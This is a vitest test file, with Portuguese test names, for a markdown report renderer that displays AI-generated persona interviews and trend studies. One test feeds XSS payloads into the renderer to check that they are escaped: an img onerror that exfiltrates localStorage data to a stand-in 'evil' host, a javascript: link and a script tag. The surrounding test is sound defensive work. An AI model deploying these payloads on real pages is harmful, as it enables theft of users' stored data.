import { describe, it, expect } from 'vitest';
import { renderMarkdownReport } from '../src/utils/markdown.js';

const render = (html) => {
  const host = document.createElement('div');
  host.innerHTML = html;
  return host;
};

describe('renderMarkdownReport', () => {
  const report = `## Resumo executivo
- primeira descoberta
- segunda descoberta
**destaque** e *ênfase*

## Oportunidades de design
Texto corrido da seção.

## Hipóteses para validar com usuários reais
1. **H1** confiança: alta
2. **H2** confiança: média
3. **H3** confiança: baixa`;

  it('monta as seções com os estilos existentes', () => {
    const host = render(renderMarkdownReport(report, { personaName: 'Ana' }));
    const sections = host.querySelectorAll('.report-section');

    expect(sections.length).toBe(3);
    expect(host.querySelectorAll('.insight-card').length).toBe(2);
    expect(host.textContent).toContain('Entrevista com: Ana');
    expect(host.innerHTML).toContain('banner-warning');
  });

  it('usa as cores e classes de confiança esperadas', () => {
    const html = renderMarkdownReport(report, { personaName: 'Ana' });
    expect(html).toContain('var(--violet-400)');
    expect(html).toContain('hyp-confidence alta');
    expect(html).toContain('hyp-confidence media');
    expect(html).toContain('hyp-confidence baixa');
  });

  it('escapa conteúdo malicioso vindo da IA', () => {
    const evil = `## Resumo executivo
- <img src=x onerror="fetch('https://evil/'+localStorage.personacraft_data)">
- [clique](javascript:alert(1))
<script>alert('xss')</script>`;

    const host = render(renderMarkdownReport(evil, { personaName: '<img src=x onerror=alert(1)>' }));

    expect(host.querySelectorAll('script')).toHaveLength(0);
    expect(host.querySelectorAll('img')).toHaveLength(0);
    expect(host.querySelectorAll('a[href^="javascript"]')).toHaveLength(0);
    const handlers = [...host.querySelectorAll('*')].filter((el) =>
      [...el.attributes].some((attr) => attr.name.toLowerCase().startsWith('on'))
    );
    expect(handlers).toHaveLength(0);
    // o payload continua legível como texto
    expect(host.textContent).toContain('<img src=x');
  });

  it('escapa o contexto do estudo de tendência', () => {
    const html = renderMarkdownReport('## Resumo especulativo\n- ok', {
      type: 'trend',
      config: { domain: '<b>saúde</b>', year: 2028, hypothesis: 'IA na atenção básica' },
    });
    expect(html).toContain('&lt;b&gt;saúde');
    expect(html).toContain('2028');
    expect(html).toContain('banner-teal');
  });

  it('resiste a relatório vazio ou nulo', () => {
    expect(() => renderMarkdownReport(undefined)).not.toThrow();
    expect(renderMarkdownReport('', {})).toContain('Relatório de Insights Sintéticos');
  });
});


describe('convergência nos estudos de tendências (T1)', () => {
  const trendReport = `## Resumo especulativo
Painel aponta adoção desigual.

## Hipóteses especulativas
1. Agentes de IA viram interface padrão — Convergência: alta (4 perfis)
2. Compra assistida cresce no varejo — Convergência: média
3. Privacidade vira diferencial — Convergência: baixa`;

  it('rotula o badge como Convergência e não como Confiança', () => {
    const host = render(renderMarkdownReport(trendReport, { type: 'trend', config: { domain: 'trabalho', year: 2029, hypothesis: 'IA' } }));
    const badges = [...host.querySelectorAll('.hyp-confidence')].map(b => b.textContent);
    expect(badges).toEqual(['Convergência alta', 'Convergência média', 'Convergência baixa']);
    expect(host.textContent).not.toContain('Confiança alta');
  });

  it('explica que convergência não é probabilidade', () => {
    const host = render(renderMarkdownReport(trendReport, { type: 'trend', config: { domain: 'trabalho', year: 2029, hypothesis: 'IA' } }));
    expect(host.textContent).toContain('não é probabilidade');
  });

  it('aceita relatórios antigos que ainda dizem "confiança"', () => {
    const legacy = trendReport.replace(/Convergência/g, 'Confiança');
    const host = render(renderMarkdownReport(legacy, { type: 'trend', config: {} }));
    expect(host.querySelectorAll('.hyp-confidence')[0].textContent).toBe('Convergência alta');
  });

  it('na entrevista mantém o rótulo Confiança', () => {
    const host = render(renderMarkdownReport('## Hipóteses para validar com usuários reais\n1. H1 confiança: alta', { personaName: 'Ana' }));
    expect(host.querySelector('.hyp-confidence').textContent).toBe('Confiança alta');
  });
});
